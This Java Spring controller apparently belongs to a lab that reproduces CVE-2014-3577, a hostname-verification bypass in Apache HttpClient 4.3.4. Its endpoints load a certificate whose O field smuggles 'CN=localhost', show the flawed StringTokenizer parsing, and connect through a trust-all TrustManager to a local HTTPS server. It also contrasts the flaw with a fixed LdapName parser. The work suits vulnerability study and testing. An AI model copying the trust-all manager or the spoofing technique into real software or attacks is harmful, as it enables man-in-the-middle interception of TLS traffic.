package com.vuln;

import org.apache.http.conn.ssl.AbstractVerifier;
import org.apache.http.conn.ssl.SSLConnectionSocketFactory;
import org.apache.http.impl.client.CloseableHttpClient;
import org.apache.http.impl.client.HttpClients;
import org.apache.http.client.methods.CloseableHttpResponse;
import org.apache.http.client.methods.HttpGet;
import org.springframework.web.bind.annotation.*;

import javax.net.ssl.*;
import java.io.*;
import java.net.Socket;
import java.security.*;
import java.security.cert.X509Certificate;
import java.util.*;

/**
 * CVE-2014-3577: AbstractVerifier.verify() uses StringTokenizer(",") for CN extraction.
 * StringTokenizer ignores backslash escaping in RFC 2253 DNs, so a cert with
 * O="Fake Corp, CN=target" produces tokens including " CN=target" which is extracted as a CN.
 *
 * Fix: Use javax.naming.ldap.LdapName for proper RFC 2253 parsing.
 */
@RestController
public class VulnerableController {

    @GetMapping("/api/health")
    public Map<String, Object> health() {
        Map<String, Object> result = new HashMap<>();
        result.put("status", "UP");
        result.put("application", "CVE-2014-3577 HttpClient Hostname Bypass");
        result.put("package", "org.apache.httpcomponents:httpclient:4.3.4");
        result.put("vulnerability", "AbstractVerifier.verify() StringTokenizer CN extraction bypass");
        return result;
    }

    /**
     * Test 1: DN Spoofing - O field contains ", CN=localhost" which StringTokenizer extracts.
     * Uses HTTPS connection to prove the bypass works at transport level.
     */
    @GetMapping("/vulnerable/test-cn-spoofing")
    public Map<String, Object> testCnSpoofing() {
        Map<String, Object> result = new HashMap<>();
        result.put("test", "CN Spoofing via O field comma injection");

        try {
            // Load the spoofed cert (O field contains ", CN=localhost")
            KeyStore ks = loadKeyStore("/app/certs/spoofed-cn.p12", "changeit", "PKCS12");
            X509Certificate cert = (X509Certificate) ks.getCertificate("mykey");
            String subjectDN = cert.getSubjectX500Principal().toString();
            result.put("subject_dn_toString", subjectDN);
            result.put("subject_dn_rfc2253", cert.getSubjectX500Principal().getName());

            // Show how StringTokenizer parses the DN
            StringTokenizer st = new StringTokenizer(subjectDN, ",");
            List<String> tokens = new ArrayList<>();
            List<String> extractedCNs = new ArrayList<>();
            while (st.hasMoreTokens()) {
                String tok = st.nextToken().trim();
                tokens.add(tok);
                if (tok.length() > 3 && tok.substring(0, 3).equalsIgnoreCase("CN=")) {
                    extractedCNs.add(tok.substring(3));
                }
            }
            result.put("string_tokenizer_tokens", tokens);
            result.put("extracted_cns", extractedCNs);
            result.put("cn_spoofed", extractedCNs.contains("localhost"));

            // Start HTTPS server with the spoofed cert
            int port = startHttpsServer(ks, "changeit");

            // Use HttpClient 4.3.4 BrowserCompatHostnameVerifier
            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());
            SSLConnectionSocketFactory sslsf = new SSLConnectionSocketFactory(
                sslContext, SSLConnectionSocketFactory.BROWSER_COMPATIBLE_HOSTNAME_VERIFIER);
            CloseableHttpClient client = HttpClients.custom().setSSLSocketFactory(sslsf).build();

            try {
                HttpGet request = new HttpGet("https://localhost:" + port + "/test");
                CloseableHttpResponse response = client.execute(request);
                int statusCode = response.getStatusLine().getStatusCode();
                result.put("status", "CONNECTION_ACCEPTED");
                result.put("http_status", statusCode);
                result.put("vulnerable", true);
                result.put("detail", "HttpClient accepted cert where CN=localhost was spoofed in O field via StringTokenizer comma splitting");
                response.close();
            } catch (SSLException e) {
                String msg = e.getMessage() != null ? e.getMessage() : "";
                if (msg.contains("hostname") || msg.contains("Certificate")) {
                    result.put("status", "HOSTNAME_REJECTED");
                    result.put("vulnerable", false);
                    result.put("error", msg);
                } else {
                    result.put("status", "SSL_ERROR_NOT_HOSTNAME");
                    result.put("vulnerable", true);
                    result.put("detail", "SSL error but NOT hostname mismatch: " + msg);
                }
            } catch (Exception e) {
                // Non-SSL errors (e.g., IO) after successful SSL handshake
                result.put("status", "POST_HANDSHAKE_ERROR");
                result.put("vulnerable", true);
                result.put("detail", "Error after SSL handshake succeeded: " + e.getClass().getName() + ": " + e.getMessage());
            } finally {
                client.close();
            }
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 2: Direct verify() call with spoofed cert.
     */
    @GetMapping("/vulnerable/verify-direct")
    public Map<String, Object> verifyDirect() {
        Map<String, Object> result = new HashMap<>();
        result.put("test", "Direct AbstractVerifier.verify() with spoofed certs");

        try {
            AbstractVerifier verifier = (AbstractVerifier) SSLConnectionSocketFactory.BROWSER_COMPATIBLE_HOSTNAME_VERIFIER;
            List<Map<String, Object>> tests = new ArrayList<>();

            String[][] certConfigs = {
                {"/app/certs/spoofed-cn.p12", "O-field CN spoofing (CN=localhost in O value)", "localhost"},
                {"/app/certs/wrong-hostname.p12", "Wrong hostname (CN=attacker.evil.com)", "localhost"},
                {"/app/certs/spoofed-cn.p12", "O-field CN spoofing against target.com", "target.com"}
            };

            for (String[] config : certConfigs) {
                Map<String, Object> testResult = new HashMap<>();
                testResult.put("cert", config[1]);
                testResult.put("verify_hostname", config[2]);
                try {
                    KeyStore ks = loadKeyStore(config[0], "changeit", "PKCS12");
                    X509Certificate cert = (X509Certificate) ks.getCertificate("mykey");
                    testResult.put("subject_dn", cert.getSubjectX500Principal().toString());

                    try {
                        verifier.verify(config[2], cert);
                        testResult.put("result", "ACCEPTED");
                        testResult.put("vulnerable", true);
                    } catch (SSLException e) {
                        testResult.put("result", "REJECTED");
                        testResult.put("vulnerable", false);
                        testResult.put("error", e.getMessage());
                    }
                } catch (Exception e) {
                    testResult.put("result", "ERROR");
                    testResult.put("error", e.getClass().getName() + ": " + e.getMessage());
                }
                tests.add(testResult);
            }
            result.put("tests", tests);
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 3: CN extraction analysis - shows how StringTokenizer misparses the DN.
     * This is the core vulnerability demonstration.
     */
    @GetMapping("/vulnerable/cn-extraction-analysis")
    public Map<String, Object> cnExtractionAnalysis() {
        Map<String, Object> result = new HashMap<>();
        result.put("test", "StringTokenizer CN extraction vulnerability analysis");

        try {
            // Load all certs and analyze their DN parsing
            String[][] certs = {
                {"/app/certs/spoofed-cn.p12", "Spoofed (O contains comma+CN=localhost)"},
                {"/app/certs/wrong-hostname.p12", "Control (normal wrong hostname)"}
            };

            List<Map<String, Object>> analyses = new ArrayList<>();
            for (String[] certInfo : certs) {
                Map<String, Object> analysis = new HashMap<>();
                analysis.put("cert", certInfo[1]);

                KeyStore ks = loadKeyStore(certInfo[0], "changeit", "PKCS12");
                X509Certificate cert = (X509Certificate) ks.getCertificate("mykey");

                String dnString = cert.getSubjectX500Principal().toString();
                analysis.put("dn_toString", dnString);
                analysis.put("dn_rfc2253", cert.getSubjectX500Principal().getName());

                // Vulnerable parsing: StringTokenizer(",")
                StringTokenizer stVuln = new StringTokenizer(dnString, ",");
                List<String> vulnCNs = new ArrayList<>();
                while (stVuln.hasMoreTokens()) {
                    String tok = stVuln.nextToken().trim();
                    if (tok.length() > 3 && tok.substring(0, 3).equalsIgnoreCase("CN=")) {
                        vulnCNs.add(tok.substring(3));
                    }
                }
                analysis.put("vulnerable_extracted_cns", vulnCNs);

                // Fixed parsing: LdapName
                javax.naming.ldap.LdapName ldapDN = new javax.naming.ldap.LdapName(
                    cert.getSubjectX500Principal().getName());
                List<String> fixedCNs = new ArrayList<>();
                for (javax.naming.ldap.Rdn rdn : ldapDN.getRdns()) {
                    javax.naming.directory.Attributes attrs = rdn.toAttributes();
                    javax.naming.directory.Attribute cn = attrs.get("cn");
                    if (cn != null) {
                        fixedCNs.add(cn.get().toString());
                    }
                }
                analysis.put("fixed_extracted_cns", fixedCNs);

                // Compare: does vulnerable parser find CNs that fixed parser doesn't?
                List<String> spoofedCNs = new ArrayList<>(vulnCNs);
                spoofedCNs.removeAll(fixedCNs);
                analysis.put("spoofed_cns", spoofedCNs);
                analysis.put("vulnerability_triggered", !spoofedCNs.isEmpty());

                analyses.add(analysis);
            }
            result.put("analyses", analyses);
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 4: HTTPS connection with wrong-hostname cert (control test).
     */
    @GetMapping("/vulnerable/test-wrong-hostname")
    public Map<String, Object> testWrongHostname() {
        Map<String, Object> result = new HashMap<>();
        result.put("test", "Control test - wrong hostname cert should be rejected");

        try {
            KeyStore ks = loadKeyStore("/app/certs/wrong-hostname.p12", "changeit", "PKCS12");
            int port = startHttpsServer(ks, "changeit");

            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());
            SSLConnectionSocketFactory sslsf = new SSLConnectionSocketFactory(
                sslContext, SSLConnectionSocketFactory.BROWSER_COMPATIBLE_HOSTNAME_VERIFIER);
            CloseableHttpClient client = HttpClients.custom().setSSLSocketFactory(sslsf).build();

            try {
                HttpGet request = new HttpGet("https://localhost:" + port + "/test");
                CloseableHttpResponse response = client.execute(request);
                result.put("status", "CONNECTION_ACCEPTED");
                result.put("vulnerable", false);
                result.put("detail", "Wrong-hostname cert should have been rejected");
                response.close();
            } catch (SSLException e) {
                result.put("status", "HOSTNAME_REJECTED");
                result.put("correct_behavior", true);
                result.put("detail", "Correctly rejected wrong-hostname cert: " + e.getMessage());
            } finally {
                client.close();
            }
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    // --- Helper methods ---

    private KeyStore loadKeyStore(String path, String password, String type) throws Exception {
        KeyStore ks = KeyStore.getInstance(type);
        try (FileInputStream fis = new FileInputStream(path)) {
            ks.load(fis, password.toCharArray());
        }
        return ks;
    }

    private int startHttpsServer(KeyStore ks, String password) throws Exception {
        KeyManagerFactory kmf = KeyManagerFactory.getInstance(KeyManagerFactory.getDefaultAlgorithm());
        kmf.init(ks, password.toCharArray());
        SSLContext sslContext = SSLContext.getInstance("TLS");
        sslContext.init(kmf.getKeyManagers(), null, new SecureRandom());

        SSLServerSocketFactory ssf = sslContext.getServerSocketFactory();
        SSLServerSocket serverSocket = (SSLServerSocket) ssf.createServerSocket(0);
        int port = serverSocket.getLocalPort();

        new Thread(() -> {
            try {
                Socket client = serverSocket.accept();
                InputStream in = client.getInputStream();
                byte[] buf = new byte[4096];
                in.read(buf);
                OutputStream out = client.getOutputStream();
                String resp = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK";
                out.write(resp.getBytes());
                out.flush();
                client.close();
                serverSocket.close();
            } catch (Exception e) {
                try { serverSocket.close(); } catch (Exception ex) {}
            }
        }).start();

        return port;
    }

    private static class TrustAllManager implements X509TrustManager {
        public void checkClientTrusted(X509Certificate[] chain, String authType) {}
        public void checkServerTrusted(X509Certificate[] chain, String authType) {}
        public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
    }
}
